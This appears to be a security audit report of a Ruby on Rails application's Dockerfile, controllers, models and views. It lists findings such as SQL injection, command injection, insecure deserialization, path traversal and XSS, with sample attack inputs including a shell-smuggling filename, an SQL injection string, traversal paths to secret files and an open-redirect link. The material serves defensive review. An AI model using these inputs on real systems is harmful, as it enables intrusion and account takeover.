
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The image never switches away from the default `root` user, so the application process (and anything it spawns) runs with UID 0. If the app is compromised via a dependency/RCE flaw or a deserialization bug, the attacker immediately has root inside the container, allowing tampering with the filesystem, package installs, and lateral movement to mounted volumes/host resources. A `RUN useradd -r app && USER app` (with ownership fixes on `/myapp`) should be added.

### [MEDIUM] `ADD . /myapp` bakes local secrets and VCS metadata into the image
- **File**: `Dockerfile:9`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the entire build context into the image layer, including any `.env`, `config/master.key`, `credentials.yml`, `*.pem`, `.git` history, or local test fixtures that are not excluded by a `.dockerignore`. These files are then readable by anyone who can pull the image or access the registry layer, and are recoverable from image history even if later deleted. Use explicit `COPY` of only required paths and ship a `.dockerignore` excluding secrets and `.git`.

### [LOW] Unpinned package installation and no apt cache cleanup
- **File**: `Dockerfile:2,7`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
...
RUN gem install bundler
```
- **Explanation**: `nodejs` is installed from the distro's unpinned repository and `bundler` is installed at whatever version is latest, so the built image is not reproducible and can silently pull a newly compromised upstream release. Additionally, the apt lists are left in the image, increasing image size and the number of packages available to an attacker. Pin versions (`nodejs=18.19.0-1~deb12u2`, `bundler -v 2.5.11`) and add `rm -rf /var/lib/apt/lists/*`.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: The controller explicitly converts the untrusted `params[:user]` hash into an unsafe hash and passes it straight to `update`, with no strong-parameter permit list. Any attribute of the `User` model can be set, including `admin` (and `admin_id`/role-like fields). A user who reaches this action can submit `user[admin]=true` and grant themselves administrator privileges, or overwrite other sensitive attributes (e.g. `email`, `password_digest` via other fields). The only filtering performed is on blank password fields, which does not restrict attribute names.

### [CRITICAL] Authorization check bypassed when `admin_id` equals "1"
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-863
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is only applied when `admin_param` is truthy, i.e. when `params[:admin_id] != "1"`. An attacker simply sets `admin_id=1` in the request (query string or body) and the admin authorization check is skipped entirely for `update_user`, `delete_user`, `get_all_users`, `dashboard`, and `analytics`. Combined with the mass assignment above, an unauthenticated/low-privileged user can set `user[admin]=true` on any account (including their own) and then delete or modify arbitrary users, achieving full account takeover and data destruction.

### [MEDIUM] User-controlled field names passed to analytics query (potential SQL injection)
- **File**: `app/controllers/admin_controller.rb:10-17,70-72`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The column list used for the analytics query is built directly from attacker-supplied parameter keys (`params[:field].keys`) and the IP value is also taken raw from `params[:ip]`. If `Analytics.hits_by_ip` interpolates these values into SQL (as such helpers typically do), an attacker can inject arbitrary SQL through the field names or the IP parameter. Even if the query is parameterized, unvalidated column names can be used to select/exfiltrate arbitrary columns. The values must be validated against an allowlist of known column names and the IP must be parsed/validated as an IP address.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unauthenticated arbitrary model access via `constantize` (IDOR / mass data exposure)
- **File**: `app/controllers/api/v1/mobile_controller.rb:8-22`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
  ...
  def show
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.find(params[:id]).to_json
    end
  end

  def index
    if params[:class]
      model = params[:class].classify.constantize
      respond_with model.all.to_json
    else
      respond_with nil.to_json
    end
  end
```
- **Explanation**: The controller skips authentication entirely and lets the client choose the ActiveRecord model to query. An attacker can request `GET /api/v1/mobile?class=User` to dump every user record (emails, password digests, tokens, PII) via `model.all.to_json`, or `GET /api/v1/mobile?class=User&id=1` to fetch any single record by ID. Any model in the application's namespace (e.g. `Admin`, `ApiKey`, `Session`, `Account`) is reachable, and `to_json` on the whole relation typically serializes every column, including secrets and password hashes. There is no allow-list of permitted classes and no ownership/authorization check on the returned record, so this is a full unauthenticated data-exfiltration primitive.

### [HIGH] Unrestricted `constantize` on user input enables arbitrary class instantiation / RCE-adjacent gadget abuse
- **File**: `app/controllers/api/v1/mobile_controller.rb:10,17`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
model = params[:class].classify.constantize
```
- **Explanation**: `params[:class]` is fully attacker-controlled and passed straight to `String#constantize`, which resolves *any* constant reachable from the top-level namespace (including non-ActiveRecord classes such as `File`, `Dir`, `Kernel`, `Open3`, `Net::HTTP`, `ERB`, `ActionMailer::Base`). The resolved object is then invoked with `.all` / `.find(...)`, and the result is serialized. Depending on the loaded gems, this allows invoking arbitrary class methods with attacker-influenced arguments (e.g. `Dir.all`/`File` methods, `Net::HTTP` request helpers, `ERB` template evaluation), which can lead to local file disclosure, SSRF, or remote code execution. The fix is to map an allow-list of permitted resource names to model classes and reject anything else.

### [MEDIUM] Ineffective access-control filter: `before_action` returning `false` no longer halts the request
- **File**: `app/controllers/api/v1/mobile_controller.rb:4,26-32`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```ruby
before_action :mobile_request?

def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: In Rails 5+, a `before_action` callback only halts the chain by rendering or redirecting; merely returning `false` does not stop the action from running. Additionally, the check is trivially bypassed: the `User-Agent` header is attacker-controlled (`curl -A "Mozilla/5.0 (iOS)"`), and `session[:mobile_param]` can be set to `"1"` by the client. Consequently the "mobile-only" restriction provides no protection at all, and the unauthenticated data-exposure endpoints above are reachable by any client.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled application-wide
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, so Rails' default CSRF token verification is not enabled for this controller (and therefore for any controller inheriting from it). Any state-changing action reachable through this controller (profile updates, payments, admin actions, etc.) can be triggered cross-site by a malicious page the victim visits while authenticated, since the session cookie is sent automatically. Re-enable `protect_from_forgery with: :exception` (or `:null_session` for API endpoints).

### [HIGH] `sanitize_font` performs no sanitization, enabling stored/reflected XSS
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper is exposed as a view helper (`helper_method :sanitize_font`) and is intended to make user-supplied CSS safe, but it returns the input verbatim. Any value passed through it (e.g. a user-configurable font/theme name) is emitted into a `<style>` block or style attribute unescaped, so an attacker can inject `</style><script>...</script>` or `expression()`/`url(javascript:...)` payloads, resulting in script execution in the context of every user who views the page (stored XSS) — potentially leading to session theft or admin account takeover.

### [MEDIUM] `administrative` authorization check does not halt request processing
- **File**: `app/controllers/application_controller.rb:34`
- **CWE**: CWE-862
- **Evidence**:
```
def administrative
  if !is_admin?
   redirect_to root_url
 end
end
```
- **Explanation**: The method issues `redirect_to` but never returns/halts. When it is invoked from within an action (rather than as a `before_action`), the action body continues to execute after the redirect, so the privileged logic still runs and its side effects (data modification, response body) are performed for non-admin users. The redirect only sets the response status/headers, so the protected code is not actually blocked. Add `and return` / `return if performed?` and enforce the check as a `before_action`.

### [MEDIUM] Untrusted `Host` header injected into generated email URLs
- **File**: `app/controllers/application_controller.rb:13`
- **CWE**: CWE-644
- **Evidence**:
```
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: `request.host_with_port` is derived from the client-supplied `Host` header and is used to build absolute URLs in all outgoing emails (password resets, invitations, notifications). An attacker who can send a request with a forged `Host` header (or via a misconfigured/proxied deployment that does not validate the host) causes the application to send legitimate emails containing links to an attacker-controlled domain, enabling phishing and credential/token theft. The host should be taken from a fixed, configured application host (e.g. `Rails.application.config.action_mailer.default_url_options`) rather than from the request.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe `constantize` on user-supplied parameter enables arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed straight into `constantize`, then the resulting class is instantiated with an attacker-controlled argument. Any class in the loaded autoload paths whose constructor performs side effects (e.g. `ActiveRecord::Base` subclasses, `ActionMailer` classes, `Gem::Installer`, `ERB`/`OpenStruct` wrappers, `Kernel#system` wrappers, or any gem class that shells out) can be instantiated. This is a well-known Rails RCE gadget primitive: e.g. `type=ActiveRecord::Base` or a class whose `.new` executes system commands leads to remote code execution. The `rescue` block only swallows the error after the side effect has already occurred.

### [CRITICAL] Path traversal / arbitrary file read in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used as the file path with no sanitization, no `File.basename`, and no confinement to the intended upload directory (`public/data`). An attacker can request `name=../../config/master.key` or `name=/etc/passwd` and the file will be streamed back to them, exposing secrets, credentials, and source code. Combined with the `constantize` issue, the attacker also chooses the class used to build the path.

### [HIGH] Missing authorization on download of other users' benefit documents
- **File**: `app/controllers/benefit_forms_controller.rb:9-17`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def download
  begin
    path = params[:name]
    file = params[:type].constantize.new(path)
    send_file file, disposition: "attachment"
  rescue
    redirect_to user_benefit_forms_path(user_id: current_user.id)
  end
end
```
- **Explanation**: The action never checks that the requested file belongs to `current_user` (or that the user is permitted to view it), and it does not verify the `user_id` route parameter against the session. Any authenticated user can enumerate and download other users' uploaded benefit forms (and, per the traversal issue, any file on disk) by guessing filenames or iterating over the directory listing exposed by `load_uploaded_files`.

### [MEDIUM] Uploaded files stored inside the public web root
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-548 (Exposure of Information Through Directory Listing) / CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Uploaded documents are written under `public/`, so they are served directly by the web server (typically `/data/<name>`) without passing through the controller's authorization checks. This bypasses the intended access control entirely: any unauthenticated visitor who knows or guesses the filename can retrieve sensitive uploaded benefit documents. The extension allow-list is also the only content control — no MIME/magic-byte validation — so a file with a `.jpg`/`.pdf` extension containing active content is stored and served from the public origin.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load on user-controlled parameter
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
```
- **Explanation**: The `user` parameter is fully attacker-controlled and passed straight into `Marshal.load`. An attacker can craft a Base64-encoded Ruby Marshal payload that instantiates arbitrary objects and triggers their `marshal_load`/`init_with` hooks, leading to remote code execution (e.g., via `Gem::Installer`, `ERB`/`Gem::Requirement` gadget chains, or `ActiveSupport::MessageVerifier`/`Gem::SpecFetcher` gadgets depending on the loaded gems). No signature, HMAC, or type check is performed before deserialization. The deserialized object is then used to set and persist a password, so the flow is directly reachable from an unauthenticated endpoint (`skip_before_action :authenticated`).

### [HIGH] Reflected XSS via `.html_safe` on user-supplied email
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
```
- **Explanation**: `params[:email]` is interpolated into the flash message and the whole string is marked `html_safe`, so any HTML/JS in the parameter is rendered unescaped in the flash output on the next page. An attacker can submit `email=<script>...</script>` to steal session cookies or perform actions as the victim. Note the success branch (line 33) does not use `html_safe`, so this is an inconsistency that reintroduces the classic Rails XSS.

### [HIGH] Weak, unsalted, deterministic password-reset token (MD5 of email)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-328 / CWE-916
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
```
- **Explanation**: The reset token is simply `user_id-MD5(email)`. It contains no random nonce, no expiry, and no server-side secret, so it is fully deterministic and guessable: an attacker who knows (or can enumerate) a user's email address computes the MD5 offline and obtains a valid token. MD5 is fast and unsalted, making brute force trivial. The token also never expires and is not invalidated after use, so a leaked token grants permanent password reset capability.

### [HIGH] Token validation bypass / nil dereference and no user binding
- **File**: `app/controllers/password_resets_controller.rb:52-61`
- **CWE**: CWE-287
- **Evidence**:
```ruby
def is_valid?(token)
  if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i
    @user = User.find_by(id: $~[:user])
    email = Digest::MD5.hexdigest(@user.email)
    return true if email == $~[:email_hash]
  end
end
```
```
- **Explanation**: The regex is unanchored, so any string containing a matching substring is accepted, and the "user id" part is entirely attacker-supplied — the token is not bound to a session or to the account being reset. Combined with the deterministic MD5 token, an attacker can reset any account. Additionally, if the id does not exist, `@user` is `nil` and `@user.email` raises `NoMethodError` (500 error / DoS and information disclosure via stack trace in dev). The method also returns `nil` (falsy) implicitly, which is fine, but the missing `false` return plus unanchored match weakens validation.

### [MEDIUM] Password reset without token re-validation / no password strength or confirmation of identity
- **File**: `app/controllers/password_resets_controller.rb:5-17`
- **CWE**: CWE-620
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
```
- **Explanation**: The password-change step never re-checks a valid reset token; it trusts a client-supplied serialized object. Any attacker can submit a crafted `user` payload to set the password of an arbitrary account (including an administrator) and take over the account. There is also no minimum password complexity or length check, allowing trivially weak passwords.

### [LOW] User enumeration in forgot-password flow
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
@user = User.find_by_email(params[:email]) unless params[:email].nil?
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
```
```
- **Explanation**: The response differs depending on whether the email exists (success message vs. error message), allowing an attacker to enumerate registered email addresses. The flow should always return the same generic message.

## app/controllers/pay_controller.rb

### [HIGH] Missing ownership check allows any user to delete another user's payment record (IDOR)
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    flash[:success] = "Successfully Deleted Entry"
  else
    flash[:error] = "Unable to process that request at this time"
  end
  redirect_to user_pay_index_path
end
```
- **Explanation**: The record is looked up by a client-supplied `params[:id]` with no scoping to `current_user` (contrast with `update_dd_info`, which binds `user_id: current_user.id`). Any authenticated user can iterate over sequential/guessed IDs and delete other users' direct-deposit/payment records, causing unauthorized destruction of financial configuration data (and denial of service for the victim's payouts). The fix is `Pay.find_by(id: params[:id], user_id: current_user.id)`.

### [MEDIUM] Unauthenticated-style decryption oracle for sensitive bank data
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-311 / CWE-327
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint accepts an arbitrary attacker-controlled ciphertext and returns its plaintext, with no ownership check that the ciphertext belongs to `current_user`. If the symmetric key is shared application-wide (as `Encryption.decrypt_sensitive_value` implies), any user who obtains another user's stored/encrypted bank account number (e.g. via a leaked API response, log, or shared link) can submit it here and receive the decrypted full account number, defeating the purpose of encrypting the value at rest. The endpoint should verify that the ciphertext maps to a record owned by `current_user` before decrypting, and should be restricted/rate-limited.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect via unvalidated `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
def create
  path = params[:url].present? ? params[:url] : home_dashboard_index_path
  ...
  redirect_to path
```
- **Explanation**: The post-login destination is taken directly from the attacker-controlled `url` parameter and passed to `redirect_to` with no validation (no `URI` parsing, no host allow-list, no check that it is a relative path). An attacker can craft a link such as `https://app.example.com/login?url=https://evil.example/phish` and, after the victim logs in, the application immediately redirects the freshly authenticated session to the attacker's site. Because the redirect happens right after successful authentication, the phishing page can impersonate the real application and capture credentials or session data, and the trust of the legitimate domain makes the attack highly effective. The same parameter is also stored in `@url` in `new` (line 7) and typically rendered back into the login form, so it can be used to build convincing phishing links. Fix: only allow relative paths (e.g. `URI.parse(url).host.nil?` / `url.start_with?('/')` and not `//`) or map the value to a known set of allowed redirect targets.

### [LOW] Unhandled exception object leaks internal error details / causes failure path
- **File**: `app/controllers/sessions_controller.rb:16`
- **CWE**: CWE-209
- **Evidence**:
```ruby
begin
  user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  ...
else
  flash[:error] = e.message
```
- **Explanation**: The `rescue` block intentionally does nothing, so `e` is only defined when `User.authenticate` raised. If authentication simply returns `nil` (wrong password, unknown user) without raising, `e` is `nil` and `e.message` raises `NoMethodError`, producing a 500 error page that may disclose stack traces/environment details depending on the Rails error-page configuration. Conversely, when a `RuntimeError` is raised, its raw message (which may contain internal details such as SQL fragments or file paths) is flashed verbatim to the user. The error handling should be rewritten to use a generic message and to distinguish the "no exception raised" case.

## app/controllers/tutorials_controller.rb

### [MEDIUM] Regular Expression Denial of Service (ReDoS) via nested quantifiers on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `^(a+)+$` is the canonical catastrophic-backtracking regex. An unauthenticated attacker (the controller skips `authenticated` and `has_info` before_actions) can send `username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` and force the regex engine to explore exponentially many partitions of the `a` run before failing, consuming a full CPU core per request. Even with Rails' 1-second `Regexp.timeout`, each request still burns a worker thread for a second, so a handful of concurrent requests can exhaust the app server's thread pool and deny service to legitimate users. The same class of issue exists in `redos_email` (line 23), whose `(([a-zA-Z0-9\-]+\.)+)` group also backtracks catastrophically on inputs such as `a@a` repeated many times followed by a non-matching character.

### [LOW] Unauthenticated exposure of security-tutoring endpoints
- **File**: `app/controllers/tutorials_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the ReDoS-prone validation endpoints and the dependency/supply-chain information endpoints, are reachable without authentication. This removes any access barrier to the resource-exhaustion issue above and publicly exposes internal security posture details (gem versions, advisories, layout paths) that aid reconnaissance.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into a raw SQL string. An attacker can submit `id = ' OR '1'='1` (or a UNION-based payload) to match arbitrary rows, and with a stacked/`UNION SELECT` payload can extract data from other tables (e.g., password hashes, session tokens) or bypass the `user` existence check entirely. Use `User.find_by(id: params[:user][:id])` instead.

### [CRITICAL] Mass assignment via `permit!` allows privilege escalation
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every attribute, including `admin`, `role`, `password_digest`, `confirmed`, or any other sensitive column on the `User` model. During signup (`create`, unauthenticated) an attacker can POST `user[admin]=true` and be created as an administrator, or set `password_digest` directly to log in as any account. Strong parameters must explicitly whitelist only intended fields.

### [HIGH] Insecure Direct Object Reference in account update
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
if user
  user.update(user_params_without_password)
  ...
  user.password = params[:user][:password]
```
- **Explanation**: The record to update is chosen by an attacker-supplied `params[:user][:id]` rather than `current_user.id`. Any authenticated user can modify another user's email, name, admin flag, and password, taking over arbitrary accounts. The update must always operate on `current_user`.

### [HIGH] Privilege escalation through permitted `admin` attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: `admin` is a privileged field that is mass-assignable from user input. Combined with the IDOR above, any user can set `admin=true` on their own or another account and gain administrative privileges. Administrative flags must never be settable from request parameters.

### [MEDIUM] Password change without verifying current password
- **File**: `app/controllers/users_controller.rb:33-35`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password is changed with no verification of the current password and no re-authentication. Combined with session hijacking or CSRF, an attacker with a stolen session can permanently take over the account. Also, the password is set but only persisted by the later `user.save!`, and `save!` raises on validation failure, producing a 500 error rather than a graceful failure.

### [MEDIUM] Unhandled exception leaks stack trace / causes DoS
- **File**: `app/controllers/users_controller.rb:36`
- **CWE**: CWE-755
- **Evidence**:
```ruby
message = true if user.save!
```
- **Explanation**: `save!` raises `ActiveRecord::RecordInvalid` when validations fail (e.g., invalid email format or password complexity), resulting in an unhandled 500 error. In development/verbose error pages this leaks internal details; in production it is an availability issue and inconsistent error handling.

## app/controllers/work_info_controller.rb

### [HIGH] Broken access control / IDOR — no authorization check on the requested user
- **File**: `app/controllers/work_info_controller.rb:3-9`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-284
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The action loads an arbitrary user record selected by the attacker-controlled `params[:user_id]` and never compares it to `current_user` (nor checks any ownership/relationship permission). The only guard is inverted: it blocks the request when the target user *is* an admin, while allowing any authenticated user to request any non-admin user's work information by iterating over IDs. This is a classic IDOR: an attacker enumerates `user_id` values and reads other users' work/employment data that they are not entitled to see. Additionally, the `redirect_to` is not followed by `return`, so the "denied" branch continues into template rendering and raises `AbstractController::DoubleRenderError` (the intended denial is not reliably enforced), and the error message is misleading. Fix: authorize `current_user` against `params[:user_id]` (or scope the query to the current user), and `return` after `redirect_to`.

## app/models/benefits.rb

### [CRITICAL] Command Injection via unsanitized filename in `system("cp ...")`
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is fully attacker-controlled (it comes from the multipart upload `Content-Disposition` header) and is interpolated directly into a shell command string passed to `system` with a single argument, so the shell interprets metacharacters. A filename such as `x; touch /tmp/pwned; #` or `$(id)` results in arbitrary command execution as the application user. The same tainted value is also used to build `full_file_name` (line 6), so the injection is reachable whenever `backup == "true"`.

### [HIGH] Path Traversal / Arbitrary File Write via `original_filename`
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `original_filename` is not sanitized (no `File.basename`, no `Rails.root.join` containment check). A filename containing `../../` sequences (e.g. `../../config/initializers/secret.rb` or `../../../tmp/x`) escapes `public/data` and lets the attacker overwrite arbitrary files writable by the Rails process, leading to remote code execution (e.g. overwriting a Ruby file that is later loaded) or data destruction. Additionally, files are written into `public/`, so uploaded content is directly served by the web server, enabling stored XSS/HTML upload if the content type is not enforced.

### [MEDIUM] Unrestricted File Upload (Arbitrary Content Type) into Web-Served Directory
- **File**: `app/models/benefits.rb:7`
- **CWE**: CWE-434
- **Evidence**:
```ruby
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The uploaded bytes are written verbatim with no validation of extension, MIME type, or content. Since the destination is under `public/`, an attacker can upload `.html`/`.svg` files containing JavaScript that will be served from the application's origin, producing stored XSS against any user visiting the URL.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as a raw MD5 digest with no salt and no key-stretching (bcrypt/Argon2/PBKDF2). MD5 is extremely fast to brute force, and rainbow tables for MD5 are freely available; identical passwords across users produce identical hashes, enabling mass cracking and precomputed lookup. Any database leak (SQLi, backup exposure, insider) immediately yields crackable credentials, which can be reused against other services. Use `has_secure_password` (bcrypt) or an Argon2id/PBKDF2 KDF with per-user salts.

### [MEDIUM] Authentication error message discloses whether an email account exists
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-203 (Observable Discrepancy) / CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: The two distinct exceptions let an attacker enumerate valid registered email addresses by observing the error text (and, if surfaced to the client, the HTTP response). This enables targeted credential stuffing/phishing and reveals PII-linked account existence. Return a single generic failure message (e.g. "Invalid email or password") for both cases.

### [MEDIUM] Authentication token is a deterministic function of the user ID
- **File**: `app/models/user.rb:59-66`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-329 (Not Using an Unpredictable Number with Seed)
- **Evidence**:
```
def generate_token(column)
  loop do
    self[column] = Encryption.encrypt_sensitive_value(self.id)
    break unless User.exists?(column => self[column])
  end
  self.save!
end
```
- **Explanation**: The `auth_token` is produced by encrypting the sequential, publicly guessable `self.id` rather than a cryptographically random value. If `Encryption.encrypt_sensitive_value` uses a static IV/key (as the commented-out `SecureRandom.hex(32)` IV line suggests is optional), the ciphertext is deterministic and identical for the same ID on every run, so tokens are stable and reproducible; knowledge of the key/IV (or a single recovered token) allows forging tokens for arbitrary user IDs and taking over accounts. Tokens should be generated with `SecureRandom.urlsafe_base64(32)` (or `SecureRandom.hex(32)`) and stored hashed, with a per-record random IV.

## app/models/work_info.rb

### [HIGH] Sensitive SSN stored in cleartext (encryption callback disabled)
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save` hook that encrypts the `SSN` column is commented out, so every `WorkInfo` record persists the raw Social Security Number in the database in plaintext. Any SQL injection, backup leak, log capture, or read-only DB access exposes all users' SSNs directly. The `encrypt_ssn`/`decrypt_ssn` methods exist but are never invoked on save, so the protection is purely cosmetic.

### [HIGH] Hardcoded/global static encryption key shared by all records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: A single global `KEY` constant is used to encrypt every user's SSN, and it is truncated to 32 bytes (`key[0..31]`) for AES-256. A static, application-wide key means: (1) the key is likely committed in source/config and extractable from the repo or environment, (2) compromise of one key decrypts every user's SSN, and (3) there is no per-subject key derivation, so identical plaintexts yield identical ciphertexts. Combined with the disabled callback, the key management provides no real confidentiality.

### [MEDIUM] CBC mode without a random IV / IV reuse across encryptions
- **File**: `app/models/work_info.rb:12-19`
- **CWE**: CWE-329
- **Evidence**:
```
  def encrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.encrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
```
- **Explanation**: The IV comes from `key_management.iv`, a per-user stored value, not a fresh random value generated per encryption operation. If the same IV is reused for multiple encryptions of the same user's data (e.g. re-saving a record, or the same IV being copied across records), CBC leaks information: identical plaintext prefixes produce identical ciphertext blocks, and XORing two ciphertexts reveals the XOR of the plaintexts. The IV should be randomly generated per encryption and stored alongside the ciphertext.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
